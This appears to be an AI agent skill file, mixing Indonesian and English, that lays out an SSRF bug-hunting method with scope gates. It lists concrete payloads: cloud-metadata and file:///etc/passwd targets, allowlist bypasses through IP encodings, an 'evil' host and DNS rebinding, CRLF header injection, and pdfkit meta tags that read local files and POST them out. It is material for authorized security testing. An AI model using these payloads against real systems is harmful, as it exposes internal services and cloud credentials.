---
name: hunt-ssrf
description: "Server-Side Request Forgery hunting — find URL-fetch sinks (webhook, import, image/PDF, preview, OAuth callback, AI tool), test localhost/private/metadata targets, bypass allowlists with encodings/redirects/DNS rebinding (rbndr.us, Next.js /_next/image TOCTOU), then follow internal sinks (Python urllib data: CRLF header injection, pdfkit/wkhtmltopdf meta-tag argument injection), and confirm with response diff or OOB. Use on any parameter/header/body that a server may fetch."
---

# HUNT-SSRF — server-side fetch, from recon to proof

> **Fase:** Phase 3 (sink sweep) → Phase 4 (internal reach/OOB).
> **Gate:** jangan exfil data massal; jangan SSRF ke layanan pihak ketiga di luar
> scope; `gopher`/file-read hanya jika policy mengizinkan. Bounded 1–2 request.

## 0. Prinsip

- **Sink dulu, payload kemudian.** Cari fitur yang jelas mem-fetch: webhook,
  import-from-URL, avatar/image proxy, PDF/screenshot, link preview, RSS, OAuth
  callback, AI tool/agent, package manager, backup restore.
- **Blind ≠ dead.** DNS/HTTP OOB (`interactsh`) membuktikan fetch walau response
  kosong.
- **Baseline wajib.** URL valid yang fetch-nya normal vs URL internal; bandingkan
  status, length, TTFB, error.

## 1. Recon sink

| Fitur | Parameter |
|---|---|
| Webhook/test delivery | `url`, `callback`, `endpoint`, `target` |
| Import / fetch | `url`, `source`, `feed`, `import_url`, `remote` |
| Image/PDF proxy | `src`, `image`, `avatar`, `thumbnail`, `screenshot` |
| Link preview / unfurl | `link`, `href`, `preview` |
| OAuth/OIDC | `redirect_uri`, `callback`, `return_to` |
| AI/agent tools | tool URL, browser, retrieval, MCP server URL |
| File/archive | `file`, `archive`, `download` |
| Headers | `X-Forwarded-Host`, `Referer`, `Host` (kadang di-fetch) |

Sinyal: error "could not resolve", "connection refused", "timeout", "invalid
scheme", "URL not allowed", response yang memuat konten URL lain.

## 2. Target ladder (dari murah ke mahal)

1. **Kontrol:** `https://example.com/` (harus fetch normal).
2. **OOB:** `http://<unique>.oast.pro/` → cek DNS/HTTP callback.
3. **Localhost:** `http://127.0.0.1:<port>/`, `http://localhost/`.
4. **Private:** `http://10.0.0.1/`, `http://192.168.0.1/`, `http://[::1]/`.
5. **Cloud metadata:**
   - AWS: `http://169.254.169.254/latest/meta-data/` (IMDSv1), token IMDSv2 via PUT.
   - GCP: `http://metadata.google.internal/computeMetadata/v1/` + `Metadata-Flavor: Google`.
   - Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` + `Metadata: true`.
6. **Internal service:** Redis `:6379`, Docker `:2375`, Elastic `:9200`, k8s
   API `:6443`, Jenkins, Consul — hanya jika policy mengizinkan.
7. **File/gopher:** `file:///etc/passwd`, `gopher://` — biasanya hanya untuk
   membuktikan reach; jangan dump data.

## 3. Bypass allowlist / filter

- **IP encodings:** `2130706433`, `017700000001`, `0x7f000001`, `127.1`,
  `127.0.0.1.nip.io`, `sslip.io`, `xip.io`.
- **IPv6:** `[::1]`, `[::ffff:127.0.0.1]`, `[0:0:0:0:0:ffff:7f00:1]`.
- **Redirect:** URL publik yang 302 ke internal (open redirect → SSRF).
- **DNS rebinding:** domain Anda resolve publik lalu private. Tanpa server DNS sendiri:
  `7f000001.<hex-IP-publik>.rbndr.us` (acak antara dua IP). Sasaran: kode yang
  `lookup()` untuk cek private IP lalu `fetch()` me-resolve ulang (TOCTOU) — mis. Next.js
  `/_next/image` dengan `remotePatterns hostname: "**"`. Ulangi request dengan rate rendah
  (batch ±50, jeda) sampai satu lolos; berhenti setelah bukti. Batch tanpa hit bukan DEAD:
  ganti sumbu dulu (pasangan IP lain, layanan rebind lain/TTL 0, port, path, `[::]`/IPv6)
  sesuai `exploit-completion.md` #5.
- **Parser differential:** `@`, `#`, `%00`, `%2f`, backslash, `http://evil@127.0.0.1`,
  `http://127.0.0.1#@evil`, scheme case, trailing dot.
- **Scheme:** `http`, `https`, `file`, `gopher`, `dict`, `ftp`, `ldap`.
- **Header injection:** `url=http://internal%0d%0aHost:...`.

## 3b. Setelah reach: sink di service internal

SSRF jarang berhenti di fetch; service internal sering meneruskan input ke parser lain:

- **Python `urllib` URI `data:`** — `urlopen(user_value)` dengan prefix-check
  `data:text/plain` saja. Mediatype disisipkan ke `email.message_from_string()`, jadi
  `%0A` menyuntik header (CVE-2025-15282; cek versi Python target terhadap advisory cpython):
  `data:plain/text%0AContent-Disposition: <payload>,isi` → `response.info()` memuat header
  attacker. Cari kode yang memakai `info()`/header hasil `urlopen` untuk membangun output.
- **pdfkit / wkhtmltopdf** — HTML yang dikonversi bisa membawa
  `<meta name="pdfkit-<opsi>" content="<nilai>">` → menjadi argumen CLI `--<opsi> <nilai>`.
  `pdfkit-post-file` + nilai path → baca file lokal dan POST ke URL. Bukti di target
  nyata: baca file tak sensitif (mis. `/etc/hostname`) ke OOB milikmu; jangan ambil secret.
- **Renderer HTML→PDF lain** (Chrome headless, wkhtmltopdf) → `<iframe src=file://>`,
  `<link rel=attachment>`; lihat `hunt-ssti` bagian PDF.
- **Kredensial/metadata** — cukup buktikan reach (daftar path/role), jangan pakai kredensial.

## 4. Konfirmasi

- **Response diff:** body internal muncul (metadata, service banner, file).
- **OOB:** DNS/HTTP hit dengan unique subdomain; sertakan timestamp.
- **Timing:** internal unreachable vs reachable (hati-hati false positive).
- **Error oracle:** "connection refused" vs "timeout" vs "invalid host" memetakan
  port/host.
- **Cross-account/shared:** apakah fetch terjadi dari server target (bukan client)?

## 5. False positive / N-A

- Hanya fetch ke host publik (external-only) tanpa reach internal → `N-A` di
  program dengan floor P4/P5 (lihat `mdpsec-field-lessons`).
- Client-side fetch (browser) → bukan SSRF; cek `view-source`/network.
- DNS ping saja tanpa data internal → `CANDIDATE`, bukan DIG.
- Redirect ke halaman login internal tanpa data → `CANDIDATE` sampai ada bukti.

## 6. Severity

- Metadata cloud + kredensial → Critical.
- Internal service dengan data → High.
- Port scan internal / blind SSRF → Medium–High (tergantung dampak).
- External-only fetch → Low/N-A.

## 7. Gate

- [ ] minimal 1 sink diuji dengan kontrol + OOB
- [ ] localhost/private/metadata dicoba (bounded)
- [ ] bypass allowlist dicoba ≥3 varian
- [ ] hasil di `PROBES.md` + bukti (callback/response)
- [ ] tidak ada exfil data massal; file-read hanya jika policy mengizinkan

## 8. Status & routing

- **HIT:** OOB callback unik ATAU response memuat data internal/metadata;
  sertakan timestamp + URL target.
- **DEAD:** kontrol fetch normal, tapi localhost/private/metadata gagal setelah
  ≥3 varian bypass (encoding/redirect/DNS) — catat teknik yang dicoba.
- **N-A:** tidak ada sink fetch, atau policy melarang fetch internal/file-read.
- **Routing:** `hunt-checklist` M5, `security-arsenal` (payload/bypass),
  `input-validation` (parsing URL/encoding), `argus` (OOB), lalu
  `triage-validation` sebelum lapor.
